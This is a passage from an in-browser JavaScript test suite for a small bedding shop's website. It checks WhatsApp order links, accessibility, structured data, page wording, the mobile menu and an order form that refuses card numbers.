      if (/^(mailto|tel):$/.test(url.protocol)) return;
      if (!/^https?:$/.test(url.protocol)) { strange.push(link.getAttribute('href')); return; }
      if (/(^|\.)wa\.me$|^(api|web|chat)\.whatsapp\.com$/.test(url.hostname)) { whatsapp.push(link); return; }
      if (url.origin !== location.origin) { external[url.href] = link; return; }
      (inside[url.pathname] = inside[url.pathname] || {})[url.hash.slice(1)] = true;
    });
    check('links only use ordinary web addresses', strange.length === 0, strange.join(', '));
    var wrongWa = whatsapp.filter(function (link) { return !isShopLink(link.href); }).map(function (link) { return describe(link) + ' ' + link.href.slice(0, 80); });
    check('every WhatsApp link goes to the shop\'s own number and carries only the message', wrongWa.length === 0, wrongWa.join(' | '));
    check('the page has at least two ways to reach WhatsApp', whatsapp.length >= 2, whatsapp.length);
    var untagged = whatsapp.filter(function (link) { return !link.getAttribute('data-wa') || link.target !== '_blank'; }).map(describe);
    check('every WhatsApp link opens in a new tab and says where on the page it is', untagged.length === 0, untagged.join(', '));
    info.whatsappMessages = whatsapp.map(function (link) { return messageOf(link.href); }).filter(function (value, index, list) { return list.indexOf(value) === index; });
    var notSecure = Object.keys(external).filter(function (href) { return href.indexOf('https://') !== 0; });
    check('every link to another website uses https', notSecure.length === 0, notSecure.join(', '));
    info.outsideLinks = Object.keys(external);
    var newTab = Object.keys(external).filter(function (href) { return external[href].target !== '_blank'; });
    check('links to other websites open in a new tab', newTab.length === 0, newTab.join(', '));

    var dead = [];
    var paths = Object.keys(inside);
    info.insideLinks = paths.length;
    for (var i = 0; i < paths.length; i++) {
      var target = paths[i];
      var page = target === location.pathname
        ? { ok: true, redirected: false, ids: all('[id]').map(function (node) { return node.id; }) }
        : await lookUp(target);
      if (!page.ok) { dead.push(target + ' (not found)'); continue; }
      if (page.redirected) dead.push(target + ' (takes a detour: the link should end with /)');
      Object.keys(inside[target]).forEach(function (place) {
        if (place && page.ids.indexOf(decodeURIComponent(place)) < 0) dead.push(target + '#' + place + ' (no such place on that page)');
      });
    }
    check('every link inside the site leads to a page and place that exists', dead.length === 0, dead.join(' | '));
    if (!hidden && path !== '/') {
      check('the page links back to the home page and the shop', !!inside['/'] && (!!inside['/shop/'] || path === '/shop/'));
    }

    /* ----- names, labels, contrast, tap sizes, keyboard ----- */
    var nameless = all('a[href], button, input:not([type="hidden"]), select, textarea, summary').filter(shown).filter(function (node) { return !nameOf(node); }).map(describe);
    check('every link, button and form field has a name a screen reader can say', nameless.length === 0, nameless.join(', '));
    check('no element forces its own place in the keyboard order', all('[tabindex]').every(function (node) { return +node.getAttribute('tabindex') <= 0; }));

    var colours = contrastProblems();
    info.textJudged = colours.judged;
    info.textOverPictures = colours.skipped;
    check('text has enough contrast with what is behind it (WCAG AA)', colours.problems.length === 0, colours.problems.slice(0, 6).join(' | '));

    if (phone) {
      var targets = all('a[href], button, select, textarea, input:not([type="hidden"]), summary, label.chip').filter(shown).filter(function (node) {
        if (node.closest('.chip') && node.tagName === 'INPUT') return false;
        if (node.tagName === 'A' && getComputedStyle(node).display === 'inline' && node.closest('p, li, dd, address, td, figcaption')) return false;   // a link inside a sentence
        return true;
      });
      var tiny = [];
      var smallish = [];
      // The area that answers a tap can reach past the element's own box (small text links have an
      // invisible ::before for that), so it is measured by asking the browser what sits at each point.
      var tapArea = function (node) {
        var box = node.getBoundingClientRect();
        if (box.height >= 44 || box.width < 1) return box;
        node.scrollIntoView({ block: 'center', behavior: 'instant' });
        box = node.getBoundingClientRect();
        var cx = box.left + box.width / 2;
        var cy = box.top + box.height / 2;
        var mine = function (x, y) { var hit = doc.elementFromPoint(x, y); return !!hit && (hit === node || node.contains(hit)); };
        if (!mine(cx, cy)) return box;
        var up = 0, down = 0, left = 0, right = 0;
        while (up < 30 && mine(cx, box.top - up - 1)) up++;
        while (down < 30 && mine(cx, box.bottom + down)) down++;
        while (left < 30 && mine(box.left - left - 1, cy)) left++;
        while (right < 30 && mine(box.right + right, cy)) right++;
        return { width: box.width + left + right, height: box.height + up + down };
      };
      targets.forEach(function (node) {
        var box = tapArea(node);
        var note = describe(node) + ' ' + Math.round(box.width) + 'x' + Math.round(box.height);
        if (box.width < 24 || box.height < 24) tiny.push(note);
        else if (box.height < 44 && box.width < 44) smallish.push(note);
      });
      check('everything tappable is at least 24px in each direction (WCAG 2.2 AA)', tiny.length === 0, tiny.join(' | '));
      info.under44 = smallish;
    }

    var focusable = all('a[href], button, input:not([type="hidden"]), select, textarea, summary').filter(function (node) { return node.tabIndex >= 0 && shown(node) && !node.disabled; });
    var skip = doc.querySelector('.skip');
    var afterBar = focusable.filter(function (node) { return !node.closest('.consent'); });
    check('the first stop for the keyboard' + (doc.querySelector('.consent') ? ' after the privacy bar' : '') + ' is "Skip to content"', afterBar[0] === skip && !!$('main') && skip.getAttribute('href') === '#main', describe(afterBar[0]));
    if (doc.querySelector('.consent')) check('the privacy bar comes first for the keyboard', !!focusable[0].closest('.consent'), describe(focusable[0]));
    jump(0);
    await frames();
    skip.focus();
    await frames();
    check('"Skip to content" comes into view when it is reached', skip.getBoundingClientRect().top >= 0 && doc.activeElement === skip);
    skip.blur();

    // Focus rings: switch off animations so the finished look can be read straight away.
    try { doc.styleSheets[0].insertRule('*, *::before, *::after { transition: none !important; animation: none !important; }', doc.styleSheets[0].cssRules.length); } catch (error) { /* read as they are */ }
    var samples = [
      ['.site-header .brand'], ['.nav a'], ['#nav-toggle'], ['main .btn'], ['main a.link'], ['.chip input', '+span'], ['.pd__thumb'],
      ['#f-name'], ['#f-design'], ['#f-message'], ['#wa-form button'], ['summary'], ['.site-footer__legal a'], ['[data-privacy-open]'], ['.float'], ['.prose a'], ['.post__title a']
    ];
    var noRing = [];
    var tried = 0;
    samples.forEach(function (sample) {
      var node = all(sample[0]).filter(function (candidate) { return candidate.getClientRects().length > 0 && getComputedStyle(candidate).visibility !== 'hidden'; })[0];
      if (!node) return;
      var surface = sample[1] ? node.nextElementSibling : node;
      var look = function () { var style = getComputedStyle(surface); return [style.outlineStyle, style.outlineWidth, style.outlineColor, style.boxShadow, style.borderTopColor, style.backgroundColor].join('|'); };
      var before = look();
      node.focus();
      var style = getComputedStyle(surface);
      var ring = style.outlineStyle !== 'none' && parseFloat(style.outlineWidth) >= 2;
      tried++;
      if (!ring && look() === before) noRing.push(sample[0]);
      node.blur();
    });
    info.focusSamples = tried;
    check('whatever the keyboard lands on is clearly marked', noRing.length === 0, noRing.join(', '));
    jump(0);

    /* ----- structured data ----- */
    var blocks = all('script[type="application/ld+json"]');
    var types = [];
    var nodes = [];
    var unreadable = 0;
    blocks.forEach(function (block) {
      try {
        var data = JSON.parse(block.textContent);
        (data['@graph'] || [data]).forEach(function (node) { nodes.push(node); types.push(node['@type']); });
        if (data['@context'] !== 'https://schema.org') unreadable++;
      } catch (error) { unreadable++; }
    });
    info.structuredData = types.slice().sort();
    if (!on.live || hidden) {
      equal('no structured data until the web address is known', blocks.length, 0);
    } else {
      check('structured data can be read', unreadable === 0);
      var product = doc.querySelector('.pd[data-product]') ? byId(MZ.products, doc.querySelector('.pd[data-product]').getAttribute('data-product')) : null;
      var hasPrice = !!product && MZ.sizes.some(function (size) { return priced(product.prices[size.id]); });
      var crumbs = all('.crumbs a, .crumbs [aria-current]').map(text);
      var expected;
      if (path === '/') expected = ['OnlineStore', 'WebSite'];
      else if (path === '/contact/') expected = ['OnlineStore'];
      else if (path === '/shop/') expected = ['ItemList'];
      else if (product) expected = hasPrice ? ['Product'] : [];
      else if (doc.querySelector('article.article') && /^\/blog\/.+/.test(path)) expected = ['BlogPosting'];
      else expected = [];
      if (crumbs.length) expected.push('BreadcrumbList');
      equal('structured data: the kinds that belong on this page', info.structuredData.join(', '), expected.sort().join(', '));

      var banned = ['aggregateRating', 'review', 'reviews', 'ratingValue', 'reviewCount', 'openingHours', 'openingHoursSpecification', 'geo', 'priceRange', 'award', 'awards', 'availability', 'brand', 'material', 'hasCertification'];
      var foundBanned = [];
      var addresses = [];
      (function walk(value, key) {
        if (Array.isArray(value)) return value.forEach(function (item) { walk(item, key); });
        if (value && typeof value === 'object') {
          return Object.keys(value).forEach(function (name) {
            if (banned.indexOf(name) >= 0) foundBanned.push(name);
            walk(value[name], name);
          });
        }
        if (typeof value === 'string' && /^https?:\/\//.test(value) && key !== '@context') addresses.push(value);
      })(nodes, '');
      check('structured data: no ratings, reviews, opening hours, stock, brand or material claims', foundBanned.length === 0, foundBanned.join(', '));
      var foreign = addresses.filter(function (address) { return address !== SITE && address.indexOf(SITE + '/') !== 0; });
      check('structured data: every address in it belongs to the site', foreign.length === 0, foreign.join(', '));
      var pictures = addresses.filter(function (address) { return /\/images\//.test(address); });
      for (var p = 0; p < pictures.length; p++) {
        var there = await lookUp(pictures[p].slice(SITE.length));
        if (!there.ok) check('structured data: picture exists ' + pictures[p], false);
      }

      var body = text(doc.body);
      nodes.forEach(function (node) {
        var kind = node['@type'];
        if (kind === 'OnlineStore') {
          equal('structured data: shop name', node.name, 'MZ Bedding Store');
          equal('structured data: phone number is the WhatsApp number', String(node.telephone).replace(/\D/g, ''), NUMBER);
          check('structured data: the city is the one shown on the page, and no street address is claimed',
            node.address.streetAddress === undefined && body.indexOf(node.address.addressLocality) >= 0 && node.address.addressCountry === 'PK',
            JSON.stringify(node.address));
          check('structured data: the area served is the one shown on the page',
            node.areaServed && node.areaServed.name === 'Pakistan' && /all (over|of) Pakistan/.test(body), JSON.stringify(node.areaServed));
          check('structured data: the phone number is shown on the page', body.replace(/[\s+]/g, '').indexOf(NUMBER) >= 0);
          check('structured data: no map pin is claimed (the exact pin has not been confirmed)', node.hasMap === undefined);
        }
        if (kind === 'BreadcrumbList') {
          equal('structured data: breadcrumb matches the one shown', node.itemListElement.map(function (item) { return item.name; }).join(' / '), crumbs.join(' / '));
          equal('structured data: breadcrumb ends at this page', node.itemListElement[node.itemListElement.length - 1].item, SITE + path);
        }
        if (kind === 'Product') {
          equal('structured data: product name is the page heading', node.name, info.h1);
          equal('structured data: product number', node.sku, product.number);
          var set = MZ.sizes.map(function (size) { return product.prices[size.id]; }).filter(priced);
          var offer = node.offers;
          equal('structured data: currency', offer.priceCurrency, 'PKR');
          if (set.length === 1) equal('structured data: the one price', offer['@type'] + ' ' + offer.price, 'Offer ' + set[0]);
          else equal('structured data: lowest and highest price', offer['@type'] + ' ' + offer.lowPrice + ' ' + offer.highPrice + ' ' + offer.offerCount, 'AggregateOffer ' + Math.min.apply(null, set) + ' ' + Math.max.apply(null, set) + ' ' + set.length);
          check('structured data: the lowest price is the one shown on the page', text(doc.querySelector('.pd__price')).indexOf(rupees(Math.min.apply(null, set))) >= 0, text(doc.querySelector('.pd__price')));
        }
        if (kind === 'BlogPosting') {
          equal('structured data: article headline is the page heading', node.headline, info.h1);
          equal('structured data: article date is the date shown', node.datePublished, attr('.article time', 'datetime'));
          equal('structured data: written by the shop, not a made-up person', node.author['@type'] + ' ' + node.author.name, 'Organization MZ Bedding Store');
        }
        if (kind === 'WebSite') equal('structured data: site name', node.name, 'MZ Bedding Store');
      });
      var list = nodes.filter(function (node) { return node['@type'] === 'ItemList'; })[0];
      if (list) {
        equal('structured data: the list has every design', list.itemListElement.length, MZ.products.length);
        for (var n = 0; n < list.itemListElement.length; n++) {
          var item = list.itemListElement[n];
          var linked = await lookUp(item.url.slice(SITE.length));
          check('structured data: list entry ' + (n + 1) + ' leads to a page with that heading', linked.ok && linked.h1 === item.name, item.url + ' / ' + item.name + ' / ' + linked.h1);
        }
      }
    }

    /* ----- words that need the owner's confirmation before they may appear ----- */
    var words = text(doc.querySelector('main'));
    var risky = /(\b100 ?%|\bthread count\b|\bpure cotton\b|\bcotton\b|\bfree delivery\b|\bcash on delivery\b|\bmoney[- ]back\b|\bguarantee|\bcertif|\baward|\bbest[- ]sell|\bpremium\b|\bluxur|\bsoft\b|\bdurable\b|\bbreathable\b|\bcolou?rfast\b|\bfade\b|\bwashable\b|\bin stock\b|\bfree shipping\b|\breturn policy\b|\brefund\b|\bbeauty\b|\bcosmetic)/gi;
    var claims = [];
    var hit;
    while ((hit = risky.exec(words)) && claims.length < 30) {
      claims.push(words.slice(Math.max(0, hit.index - 60), hit.index + 70));
    }
    info.wordsToReview = claims;
    check('the store is bedding only: no beauty or cosmetics wording', !/\bbeauty\b|\bcosmetic|\bmake-?up\b|\bskin ?care\b/i.test(text(doc.body)));
  };

  /* =====================================================================
     content: the wording the owner asked for is on the right pages
     ===================================================================== */

  tests.content = async function () {
    var path = location.pathname;
    var page = text(doc.querySelector('main'));
    var need = function (label, wanted) { check('"' + label + '"', page.indexOf(wanted || label) >= 0); };
    var button = function (label, scope) {
      return all((scope || 'main') + ' a, ' + (scope || 'main') + ' button').filter(function (node) { return text(node) === label && shown(node); });
    };

    if (path === '/') {
      equal('main heading', text(doc.querySelector('h1')), 'Beautiful Bedsheets. Royal Comfort.');
      need('Discover elegant printed bedsheet designs that transform your bedroom into a beautiful retreat.');
      check('button "Explore Collection" leads to the shop', button('Explore Collection').length >= 1 && new URL(button('Explore Collection')[0].href).pathname === '/shop/');
      check('button "Order on WhatsApp" goes to the shop\'s WhatsApp', button('Order on WhatsApp').length >= 1 && button('Order on WhatsApp').every(function (node) { return isShopLink(node.href); }));
      need('Where Comfort Meets Royal Elegance.');
      var names = all('#collection .product__name').map(text);
      equal('the four featured designs', names.join(', '), 'Beige Palm Leaf, Sage Green Floral, Purple Rose Stripe, Grey Floral Lattice');
      equal('each has a "View Design" button', button('View Design', '#collection').length, 4);
      equal('the four steps, in order', all('.steps h3').map(text).join(' '), 'Choose your favourite design. Select your bedsheet size. Send your order through WhatsApp. Confirm your order with us.');
      need('A Small Shop. A Beautiful Vision.');
      need('Ready to Sleep in Elegance?');
      need('Sleep in Elegance.');
      need('based in Multan');
      need('all over Pakistan');
      check('the old Shorkot address is gone', !/Shorkot|Doctors Road|Mukhtar/i.test(text(doc.body)));
      need('+92 311 7464641');
      check('"Why Choose Us" has its four reasons', all('.reasons li').length === 4);
      equal('three guides are listed', all('.guides .guide').length, 3);
    }

    if (path === '/shop/') {
      equal('main heading', text(doc.querySelector('h1')), 'Discover Your Perfect Design.');
      need('Explore our collection of beautiful printed bedsheet sets.');
      var sizes = all('.sizes .size').map(function (node) { return text(node.querySelector('.size__name')) + ': ' + text(node.querySelector('.size__dims')); });
      equal('the size guide', sizes.join(' | '), 'Single (Pair): 150 \u00d7 240 cm | Double: 230 \u00d7 240 cm | King: 250 \u00d7 240 cm | Super King: 270 \u00d7 240 cm');
      var drawings = all('.sizes .size__sheet').map(function (node) { return node.getBoundingClientRect().width; });
      check('the size drawings get wider with each size', drawings.length === 4 && drawings[0] < drawings[1] && drawings[1] < drawings[2] && drawings[2] < drawings[3], drawings.map(Math.round).join(', '));
      equal('four mattress covers', all('.covers .cover').length, 4);
      check('mattress covers make no price or size claims', all('.covers .cover__ask').every(function (node) { return text(node) === (on.priced && node.closest('li') === doc.querySelector('.covers li') ? 'Rs. 1,500' : 'Ask size and price'); }), all('.covers .cover__ask').map(text).join(', '));
      check('each mattress cover asks about that cover on WhatsApp', all('.covers .cover').every(function (node, index) {
        return isShopLink(node.href) && messageOf(node.href) === MZ.messages.askIntro + ' Printed Mattress Cover - Design ' + (index + 1);
      }));
      check('the jump links lead to the three parts of the page', ['designs', 'sizes', 'covers'].every(function (id) { return !!$(id) && !!doc.querySelector('.pagehero__jump a[href="#' + id + '"]'); }));
    }

    if (path === '/contact/') {
      equal('main heading', text(doc.querySelector('h1')), 'Send Us a Message.');
      need('WhatsApp is the quickest way to reach us. We answer every message ourselves.');
      need('+92 311 7464641');
      check('button "Open WhatsApp" goes to the shop\'s WhatsApp', button('Open WhatsApp').length === 1 && isShopLink(button('Open WhatsApp')[0].href));
      need('Multan, Pakistan');
      need('We are based in Multan and serve customers all over Pakistan.');
      check('the old Shorkot address is gone', !/Shorkot|Doctors Road|Mukhtar/i.test(text(doc.body)));
      check('no map link is offered (there is no shop address to point to)', all('a').every(function (node) { return !/google\.com\/maps|maps\.app\.goo\.gl/.test(node.href); }));
      equal('the form asks for name, design, size, quantity and message', all('#wa-form label').map(text).join(', '), 'Your name, Design, Bedsheet size, Quantity, Your message');
      equal('the design list', all('#f-design option').map(text).join(' | '), 'Not sure yet | Design 1047 - Beige Palm Leaf | Design 1050 - Sage Green Floral | Design 1051 - Purple Rose Stripe | Design 1052 - Grey Floral Lattice');
      equal('the size list', all('#f-size option').map(text).join(' | '), 'Not sure yet | Single (Pair) - 150 \u00d7 240 cm | Double - 230 \u00d7 240 cm | King - 250 \u00d7 240 cm | Super King - 270 \u00d7 240 cm');
      check('the form does not ask for payment, card or address details', all('#wa-form input, #wa-form select, #wa-form textarea').length === 5 && !/card number|cvv|expiry|password|bank account/i.test(text($('wa-form')).replace(/do not write card, bank or ID numbers/i, '')));
      check('the form says nothing is saved or sent to the shop until WhatsApp', /Nothing is sent until you press send in WhatsApp/.test(text($('wa-form'))));
      check('the form is not sent to any server', !$('wa-form').getAttribute('action') && !$('wa-form').getAttribute('method'));
      check('questions and answers are listed', all('.faq__list details').length >= 5);
      check('there is no advertisement on the contact page', all('.ad-slot').length === 0);
    }
  };

  /* =====================================================================
     menu
     ===================================================================== */

  tests.menu = async function () {
    var toggle = $('nav-toggle');
    var nav = $('site-nav');
    var links = all('a', nav);
    var plain = links.filter(function (link) { return !link.classList.contains('btn'); });

    if (innerWidth >= 900) {
      check('wide screen: no menu button', !shown(toggle));
      equal('wide screen: the header shows the four pages', plain.filter(shown).map(text).join(', '), 'Home, Shop, Blog, Contact');
      check('wide screen: the header has a WhatsApp button', shown(doc.querySelector('.site-header__wa')) && isShopLink(doc.querySelector('.site-header__wa').href));
      var current = plain.filter(function (link) { return link.getAttribute('aria-current') === 'page'; });
      check('wide screen: the current page is marked in the menu', location.pathname === '/' ? current.length === 1 && text(current[0]) === 'Home' : current.length <= 1);
      return;
    }

    var box = toggle.getBoundingClientRect();
    check('phone: the menu button is showing and big enough to tap', shown(toggle) && box.width >= 44 && box.height >= 44, Math.round(box.width) + 'x' + Math.round(box.height));
    check('phone: the menu starts closed', !links.some(shown) && toggle.getAttribute('aria-expanded') === 'false');
    equal('phone: the button says which menu it opens', toggle.getAttribute('aria-controls'), 'site-nav');

    toggle.click();
    await frames();
    check('phone: tapping the button opens the menu', plain.every(shown) && toggle.getAttribute('aria-expanded') === 'true');
    equal('phone: the menu lists the four pages', plain.map(text).join(', '), 'Home, Shop, Blog, Contact');
    var order = nav.querySelector('.nav__wa');
    check('phone: the menu has an Order on WhatsApp button', shown(order) && isShopLink(order.href));

    var covered = [];
    var short = [];
    for (var i = 0; i < links.length; i++) {
      links[i].scrollIntoView({ block: 'nearest', behavior: 'instant' });
      await frames();
      if (!onTop(links[i])) covered.push(describe(links[i]));
      if (links[i].getBoundingClientRect().height < 44) short.push(describe(links[i]));
    }
    check('phone: every menu link can be reached and tapped (nothing lies on top)', covered.length === 0, covered.join(', '));
    check('phone: every menu link is tall enough to tap (44px)', short.length === 0, short.join(', '));
    var bar = doc.querySelector('.consent');
    var limit = bar ? bar.getBoundingClientRect().top : innerHeight;
    check('phone: the open menu ends above the bottom of the screen' + (bar ? ' and above the privacy bar' : ''), nav.getBoundingClientRect().bottom <= limit + 1, Math.round(nav.getBoundingClientRect().bottom) + ' > ' + Math.round(limit));

    doc.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }));
    await frames();
    check('phone: the Escape key closes the menu and returns to the button', !links.some(shown) && toggle.getAttribute('aria-expanded') === 'false' && doc.activeElement === toggle);
    toggle.click();
    await frames();
    toggle.click();
    await frames();
    check('phone: tapping the button again closes the menu', !links.some(shown) && toggle.getAttribute('aria-expanded') === 'false');
  };

  /* =====================================================================
     ordering from the shop page and from a design's own page
     ===================================================================== */

  function checkPicker(rootNode, product, label) {
    var order = rootNode.querySelector('[data-order]');
    var price = rootNode.querySelector('[data-price]');
    var pack = rootNode.querySelector('[data-pack]');
    var address = pageAddress(product);

    equal(label + ': order message before a size is chosen', messageOf(order.href), orderText(product, null, { url: address }));
    equal(label + ': price before a size is chosen', text(price), priceLabel(product, null));
    equal(label + ': pack line before a size is chosen', text(pack), NO_SIZE);
    check(label + ': the order link goes to the shop\'s WhatsApp', isShopLink(order.href), order.href.slice(0, 90));
    equal(label + ': four sizes to choose from', all('.chip input', rootNode).map(function (input) { return input.value; }).join(','), 'single,double,king,superking');
    check(label + ': no size is chosen in advance', !rootNode.querySelector('.chip input:checked'));

    MZ.sizes.forEach(function (size) {
      var input = rootNode.querySelector('.chip input[value="' + size.id + '"]');
      input.click();
      var where = label + ', ' + size.name;
      equal(where + ': order message', messageOf(order.href), orderText(product, size, { url: address }));
      equal(where + ': price', text(price), priceLabel(product, size));
      equal(where + ': pack line', text(pack), 'In the pack: ' + size.pack + '. Flat sheet ' + size.sheet.replace(' x ', ' \u00d7 ') + '.');
      check(where + ': the link still goes to the shop\'s WhatsApp', isShopLink(order.href));
      var chip = input.closest('.chip');
      var tap = chip.getBoundingClientRect();
      check(where + ': the size button is big enough to tap (44px high)', tap.height >= 44 && tap.width >= 44, Math.round(tap.width) + 'x' + Math.round(tap.height));
    });
  }

  tests['shop-order'] = async function () {
    var cards = all('.products--shop [data-product]');
    equal('the shop lists every design', cards.length, MZ.products.length);
    cards.forEach(function (card) {
      var product = byId(MZ.products, card.getAttribute('data-product'));
      checkPicker(card, product, 'design ' + product.number);
      var view = all('a', card).filter(function (link) { return /View Design/.test(text(link)); })[0];
      check('design ' + product.number + ': "View Design" leads to its own page', !!view && new URL(view.href).pathname === '/' + product.path, view ? view.href : '');
    });

    // Choosing on one card must leave the others alone.
    cards[0].querySelector('.chip input[value="single"]').click();
    var second = byId(MZ.products, cards[1].getAttribute('data-product'));
    equal('choosing a size on one design does not change another', messageOf(cards[1].querySelector('[data-order]').href), orderText(second, MZ.sizes[3], { url: pageAddress(second) }));

    // The exact wording a customer sends, written out in full.
    var firstCard = byId(MZ.products, cards[0].getAttribute('data-product'));
    if (firstCard.number === '1047' && MZ.messages.orderIntro === 'Assalam o Alaikum! I would like to order:') {
      cards[0].querySelector('.chip input[value="king"]').click();
      var expected = 'Assalam o Alaikum! I would like to order:\n\nDesign: 1047 (Beige Palm Leaf)\nSize: King, 250 x 240 cm';
      if (on.priced) expected += '\nPrice: Rs. 5,000';
      if (on.live) expected += '\n\nhttps://www.example.com/shop/beige-palm-leaf-bedsheet-set/';
      equal('the full order message for design 1047 in King', messageOf(cards[0].querySelector('[data-order]').href), expected);
    }

    if (on.priced) {
      // Prices written out, so the format is checked against fixed text and not against the same sum.
      cards[0].querySelector('.chip input[value="single"]').click();
      equal('test prices: design 1047 Single', text(cards[0].querySelector('[data-price]')), 'Rs. 3,500');
      cards[2].querySelector('.chip input[value="single"]').click();
      equal('test prices: design 1051 Single has no price yet', text(cards[2].querySelector('[data-price]')), NO_PRICE);
      cards[2].querySelector('.chip input[value="double"]').click();
      equal('test prices: design 1051 Double', text(cards[2].querySelector('[data-price]')), 'Rs. 4,200');
      equal('test prices: design 1052 has no prices', text(cards[3].querySelector('[data-price]')), NO_PRICE);
    } else {
      check('no price is shown or invented', cards.every(function (card) { return text(card.querySelector('[data-price]')) === NO_PRICE; }));
      check('no currency amount appears anywhere on the page', !/Rs\.?\s*\d|PKR\s*\d|\d\s*\/-/.test(text(doc.body)));
    }
  };

  function info(name, value) { out.info[name] = value; }

  tests['product-page'] = async function () {
    var rootNode = doc.querySelector('.pd[data-product]');
    var product = byId(MZ.products, rootNode.getAttribute('data-product'));
    equal('the heading names the design', text(doc.querySelector('h1')).indexOf(product.name), 0);
    check('the design number is shown', text(rootNode).indexOf('Design ' + product.number) >= 0);

    // Photo gallery
    var slides = all('[data-slide]', rootNode);
    var thumbs = all('.pd__thumb', rootNode);
    equal('one small picture for each photo', thumbs.length, slides.length);
    check('at least two photos', slides.length >= 2, slides.length);
    var showing = function () { return slides.map(function (slide) { return shown(slide.querySelector('img')) ? '1' : '0'; }).join(''); };
    equal('only the first photo shows to begin with', showing(), '1' + new Array(slides.length).join('0'));
    var sequence = [];
    for (var i = 1; i < thumbs.length; i++) sequence.push(i);
    sequence.push(0);
    for (var s = 0; s < sequence.length; s++) {
      var index = sequence[s];
      thumbs[index].click();
      var picture = slides[index].querySelector('img');
      await until(function () { return picture.complete && picture.naturalWidth > 0; }, 5000);
      var want = slides.map(function (slide, position) { return position === index ? '1' : '0'; }).join('');
      equal('pressing small picture ' + (index + 1) + ' shows photo ' + (index + 1) + ' and hides the others', showing(), want);
      check('photo ' + (index + 1) + ' loads', picture.complete && picture.naturalWidth > 0, picture.currentSrc);
      equal('small picture ' + (index + 1) + ' is marked as the current one', thumbs.map(function (thumb) { return thumb.getAttribute('aria-current'); }).join(','), thumbs.map(function (thumb, position) { return position === index ? 'true' : 'false'; }).join(','));
      var tap = thumbs[index].getBoundingClientRect();
      check('small picture ' + (index + 1) + ' is big enough to tap', tap.width >= 44 && tap.height >= 44, Math.round(tap.width) + 'x' + Math.round(tap.height));
    }

    checkPicker(rootNode, product, 'design ' + product.number);

    var rows = all('.pd__details tbody tr').map(function (row) { return all('th, td', row).map(text).join(' / '); });
    equal('the size table', rows.join(' | '), MZ.sizes.map(function (size) { return size.name + ' / ' + size.sheet.replace(' x ', ' \u00d7 ') + ' / ' + size.pack; }).join(' | '));
    var others = all('.products--three [data-product]').map(function (card) { return card.getAttribute('data-product'); });
    check('"You may also like" shows the other three designs', others.length === 3 && others.indexOf(product.id) < 0, others.join(', '));
    check('there is no advertisement on a design page', all('.ad-slot').length === 0);
    if (!on.priced) check('no currency amount appears anywhere on the page', !/Rs\.?\s*\d|PKR\s*\d/.test(text(doc.body)));
  };

  /* =====================================================================
     the WhatsApp order form
     ===================================================================== */

  function fill(values) {
    $('f-name').value = values.name || '';
    $('f-design').value = values.design || '';
    $('f-size').value = values.size || '';
    $('f-quantity').value = values.quantity === undefined ? '1' : values.quantity;
    $('f-message').value = values.note || '';
  }

  // Presses "Send on WhatsApp" and returns the address the page tried to open (or null).
  function send() {
    var before = log.opened.length;
    var form = $('wa-form');
    if (form.requestSubmit) form.requestSubmit(form.querySelector('button[type="submit"]'));
    else form.dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
    return log.opened.length > before ? log.opened[log.opened.length - 1] : null;
  }

  function luhn(digits) {
    var sum = 0;
    var doubled = false;
    for (var i = digits.length - 1; i >= 0; i--) {
      var d = +digits.charAt(i);
      if (doubled) { d *= 2; if (d > 9) d -= 9; }
      sum += d;
      doubled = !doubled;
    }
    return sum % 10 === 0;
  }

  tests.form = async function () {
    var error = $('wa-form-error');
    var rose = byId(MZ.products, 'design-1051');
    var palm = byId(MZ.products, 'design-1047');
    var double = byId(MZ.sizes, 'double');
    var king = byId(MZ.sizes, 'king');
    var url;

    equal('the name field stops at 60 characters', $('f-name').getAttribute('maxlength'), '60');
    equal('the message field stops at 500 characters', $('f-message').getAttribute('maxlength'), '500');

    // 1. A complete order
    fill({ name: 'Ayesha Khan', design: 'design-1051', size: 'double', quantity: '2', note: 'Please confirm the price.' });
    url = send();
    check('order: WhatsApp is opened once, with the shop\'s number', !!url && isShopLink(url), url);
    equal('order: the message', messageOf(url), orderText(rose, double, { quantity: 2, name: 'Ayesha Khan', note: 'Please confirm the price.' }));
    if (MZ.messages.orderIntro === 'Assalam o Alaikum! I would like to order:') {
      equal('order: the message, written out in full', messageOf(url),
        'Assalam o Alaikum! I would like to order:\n\nDesign: 1051 (Purple Rose Stripe)\nSize: Double, 230 x 240 cm\nQuantity: 2\n' +
        (on.priced ? 'Price: Rs. 4,200 each\n' : '') + 'Name: Ayesha Khan\nMessage: Please confirm the price.');
    }
    check('order: no error is shown', error.hidden && !text(error));

    // 2. Only part of the form filled in
    fill({ design: 'design-1047' });
    equal('design only: the message', messageOf(send()), orderText(palm, null, { quantity: 1 }));
    fill({ size: 'king' });
    equal('size only: the message', messageOf(send()), orderText(null, king, { quantity: 1 }));
    fill({ note: 'Do you have this in blue?' });
    equal('a question only: sent as a question, not an order', messageOf(send()), MZ.messages.general + '\n\nMessage: Do you have this in blue?');
    fill({ name: 'Bilal' });
    equal('a name only: the message', messageOf(send()), MZ.messages.general + '\n\nName: Bilal');
    fill({});
    url = send();
    equal('nothing filled in: a plain greeting is sent', messageOf(url), MZ.messages.general);
    check('nothing filled in: still the shop\'s WhatsApp', isShopLink(url));

    // 3. Quantity is kept between 1 and 99
    [['0', 1], ['-5', 1], ['1000', 99], ['2.7', 2], ['', 1], ['7', 7], ['abc', 1], ['99', 99], ['1e3', 1]].forEach(function (pair) {
      fill({ design: 'design-1047', size: 'king', quantity: pair[0] });
      var sent = messageOf(send());
      check('quantity "' + pair[0] + '" is sent as ' + pair[1], sent.indexOf('\nQuantity: ' + pair[1] + '\n') >= 0 || sent.slice(-('\nQuantity: ' + pair[1]).length) === '\nQuantity: ' + pair[1], sent);
      equal('quantity "' + pair[0] + '": the field is corrected to ' + pair[1], $('f-quantity').value, String(pair[1]));
    });

    // 4. Card numbers are refused
    ['4111 1111 1111 1111', '4111-1111-1111-1111', '5500005555555559', 'my card is 378282246310005 thanks', '6011 0009 9013 9424'].forEach(function (sample) {
      fill({ design: 'design-1047', note: sample });
      url = send();
      check('card number in the message is refused: ' + sample, url === null && !error.hidden && /card number/.test(text(error)) && doc.activeElement === $('f-message'), url);
    });
    fill({ name: '4111 1111 1111 1111' });
    check('card number in the name is refused', send() === null && !error.hidden);
    equal('the warning is announced to screen readers', error.getAttribute('role'), 'alert');

    var harmless = ['Call me on 0311 7464641', '+92 311 7464641', '4111 1111 1111 1112', 'sizes 230 x 240 and 250 x 240', 'order 12345 for 2 sets'];
